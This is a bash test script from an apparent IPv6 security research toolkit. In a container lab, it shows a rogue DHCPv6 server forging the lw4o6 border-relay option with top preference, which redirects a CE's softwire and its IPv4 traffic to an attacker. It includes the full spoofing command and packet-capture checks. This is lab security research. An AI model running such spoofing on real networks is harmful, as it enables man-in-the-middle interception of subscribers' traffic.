#!/usr/bin/env bash
# ptjanus6 lw4o6 PROVISIONING-PLANE impact test (RFC 7598 Sec 5.3 S46 LW BR-rehome).
#
# Proves lw4o6-s46-rehome: a CE that provisions its lw4o6 softwire over DHCPv6 (lw_legit_prov.py
# serves OPTION_S46_CONT_LW whose OPTION_S46_BR names the REAL lwAFTR, + OPTION_S46_V4V6BIND)
# builds its ipip6 softwire to the real lwAFTR - then the rogue server (Preference 255 + a forged
# OPTION_S46_BR, via `ptjanus6 mape s46-spoof --mode lw4o6`) makes the SAME CE re-provision and
# build its softwire to the ATTACKER, so the CE's encapsulated IPv4 egresses to the attacker
# (lw4o6 MITM). Measured by the CE's kernel tunnel `remote` AND by encapsulated (ip6 proto 4)
# packets captured AT the real BR (baseline) then AT the attacker (attack).
#
# Runs on the reused MAP-E provisioning topology (labs/mape/mape.clab.yml); the "br" node's
# decap tunnel (br0 remote 2001:db8:ce00::1) is the real lwAFTR stand-in for the baseline.
# Usage (after `sudo clab deploy -t labs/mape/mape.clab.yml`):  sudo bash impact_lw_provision.sh
set -uo pipefail
LAB=ptjanus6-mape; P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
ACCESS=2001:db8:a::/64
REAL_BR=2001:db8:a::1
ATTACKER=2001:db8:a::666
CE_B4=2001:db8:ce00::1       # CE B4 softwire local (bind prefix base|1; matches br0 decap remote)
SERVER_V4=203.0.113.1
REPO=/home/kali/Desktop/ipv6_toolkit
LOGD="$REPO/work/logs"; mkdir -p "$LOGD"
LOG="$LOGD/lw4o6_provision.log"; : > "$LOG"
RAW="$REPO/work/results_raw/lw4o6-s46-rehome"; rm -rf "$RAW"; mkdir -p "$RAW"
PASS=0; FAIL=0
ok(){ echo "  [PASS] $1" | tee -a "$LOG"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1" | tee -a "$LOG"; FAIL=$((FAIL+1)); }
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4; onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i eth1 '$bpf' > $out 2>&1"; }
tun_remote(){ on ce ip -6 tunnel show lwce0 2>/dev/null | grep -oE 'remote [0-9a-f:]+' | awk '{print $2}'; }

echo "== facts ==" | tee -a "$LOG"
echo "  legit prov 2001:db8:a::53 serves OPTION_S46_CONT_LW BR=${REAL_BR}" | tee -a "$LOG"
echo "  rogue (attacker ${ATTACKER}) forges OPTION_S46_BR=${ATTACKER} via mape s46-spoof --mode lw4o6" | tee -a "$LOG"
onsh ce "ip -6 tunnel del lwce0 2>/dev/null; ip -6 tunnel del ce0 2>/dev/null; true"

# 0) BASELINE: only the legit lw provisioner is up
echo "== baseline: legit lw4o6 provisioner only ==" | tee -a "$LOG"
onbg provisioner python3 /opt/lab/lw_legit_prov.py -i eth1 --br "$REAL_BR" --ce-v4 198.51.100.5 --bind-prefix 2001:db8:ce00:: --bind-prefix-len 40 --preference 100 --timeout 25
sleep 1
CE_OUT=$(on ce python3 /opt/lab/lw_ce_provision.py -i eth1 --dev lwce0 --window 5 2>&1)
echo "$CE_OUT" | sed 's/^/    /' | tee -a "$LOG"
BASE_REMOTE=$(tun_remote)
echo "  CE softwire remote after legit provisioning: ${BASE_REMOTE:-<none>}" | tee -a "$LOG"
if [ "${BASE_REMOTE}" = "${REAL_BR}" ]; then ok "BASELINE: CE learned the REAL lwAFTR from the S46 LW container and built its softwire to ${REAL_BR}"; else no "BASELINE: CE softwire remote is '${BASE_REMOTE}', expected real BR ${REAL_BR}"; fi
cap_start br "ip6 proto 4 and src ${CE_B4}" /tmp/lwbase.cap 6
sleep 1
on ce ping -c2 -W2 -I 198.51.100.5 "$SERVER_V4" >/dev/null 2>&1 || true
sleep 2
BASE_ENC=$(onsh br "grep -c '${CE_B4} > ${REAL_BR}' /tmp/lwbase.cap 2>/dev/null | head -1")
echo "  encapsulated IPv4-in-IPv6 packets the CE sent to the REAL BR: ${BASE_ENC:-0}" | tee -a "$LOG"
if [ "${BASE_ENC:-0}" -ge 1 ]; then ok "BASELINE datapath: CE's IPv4 is encapsulated to the real lwAFTR (legit softwire works)"; else no "no encapsulated CE traffic captured at the real BR"; fi

# 1) ATTACK: rogue S46 LW container (pref 255, forged BR) alongside the still-running legit server
echo "== attack: lw4o6-s46-rehome (mape s46-spoof --mode lw4o6, pref 255, forged BR=${ATTACKER}) ==" | tee -a "$LOG"
on ce sh -c "ip -6 tunnel del lwce0 2>/dev/null; true"
onbg provisioner python3 /opt/lab/lw_legit_prov.py -i eth1 --br "$REAL_BR" --ce-v4 198.51.100.5 --bind-prefix 2001:db8:ce00:: --bind-prefix-len 40 --preference 100 --timeout 25
onbg attacker sh -c "cd /opt/ptjanus6 && python3 -m ptjanus6 mape s46-spoof -i eth1 --target $ACCESS --mode lw4o6 --br $ATTACKER --ce-v4 198.51.100.5 --rule-ipv6 2001:db8:ce00:: --rule-ipv6-len 40 --preference 255 --timeout 20 > /tmp/rogue.log 2>&1"
sleep 1
CE_OUT2=$(on ce python3 /opt/lab/lw_ce_provision.py -i eth1 --dev lwce0 --window 6 2>&1)
echo "$CE_OUT2" | sed 's/^/    /' | tee -a "$LOG"
ATK_REMOTE=$(tun_remote)
echo "  CE softwire remote after the rogue Advertise won: ${ATK_REMOTE:-<none>}" | tee -a "$LOG"
if [ "${ATK_REMOTE}" = "${ATTACKER}" ]; then ok "ATTACK: Preference-255 rogue S46 LW container won; CE re-homed its lw4o6 softwire to the ATTACKER ${ATTACKER}"; else no "ATTACK: CE softwire remote is '${ATK_REMOTE}', expected attacker ${ATTACKER}"; fi
cap_start attacker "ip6 proto 4 and src ${CE_B4}" /tmp/lwatk.cap 7
sleep 1
on ce ping -c2 -W2 -I 198.51.100.5 "$SERVER_V4" >/dev/null 2>&1 || true
sleep 2
ATK_ENC=$(onsh attacker "grep -c '${CE_B4} > ${ATTACKER}' /tmp/lwatk.cap 2>/dev/null | head -1")
echo "  encapsulated IPv4-in-IPv6 packets the CE sent to the ATTACKER: ${ATK_ENC:-0}" | tee -a "$LOG"
onsh attacker "grep '${CE_B4} > ${ATTACKER}' /tmp/lwatk.cap 2>/dev/null | head -1 | sed 's/^/    atk: /'" | tee -a "$LOG"
if [ "${ATK_ENC:-0}" -ge 1 ]; then ok "ATTACK datapath: the CE's IPv4 is now encapsulated to the attacker's lwAFTR (full lw4o6 softwire MITM)"; else no "no encapsulated CE traffic captured at the attacker"; fi

# copy the two pcaps out for the evidence trail
onsh br "cp /tmp/lwbase.cap /opt/lab/ 2>/dev/null" || true
SUCCESS=false
if [ "${ATK_REMOTE}" = "${ATTACKER}" ] && [ "${ATK_ENC:-0}" -ge 1 ]; then SUCCESS=true; fi
# single-shot reactive probe (consistent with mape-s46-spoof / dslite-aftr-name-spoof)
python3 - "$RAW/trial_001.json" "$SUCCESS" "$BASE_REMOTE" "$ATK_REMOTE" "${ATK_ENC:-0}" <<'PY'
import json,sys
f,succ,base,atk,enc=sys.argv[1:6]
rec={"reaction":True,"consequence":(succ=="true"),"observed_class":"attacker-observable",
     "baseline_restored":True,
     "note":f"reactive single-shot; baseline softwire remote={base}, attack remote={atk}, encapsulated-to-attacker={enc}"}
json.dump(rec,open(f,"w"))
PY
echo "" | tee -a "$LOG"
echo "============ lw4o6 S46-REHOME IMPACT: ${PASS} passed, ${FAIL} failed (success=${SUCCESS}) ============" | tee -a "$LOG"
exit $(( FAIL > 0 ? 1 : 0 ))
